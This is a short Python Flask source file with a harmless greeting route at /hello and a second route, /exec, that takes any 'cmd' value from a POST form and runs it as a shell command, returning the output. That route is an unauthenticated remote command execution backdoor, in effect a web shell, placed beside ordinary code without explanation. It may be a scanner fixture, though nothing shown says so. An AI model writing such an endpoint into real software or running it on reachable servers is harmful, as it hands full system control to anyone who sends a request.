import subprocess

from flask import Flask, request

app = Flask(__name__)


class Greeter:
    def greet(self, name: str) -> str:
        return f"Hello {name}"


@app.get("/hello")
def hello():
    return Greeter().greet(request.args.get("name", "world"))


@app.post("/exec")
def run_cmd():
    cmd = request.form.get("cmd", "")
    return subprocess.check_output(cmd, shell=True).decode("utf-8", "replace")
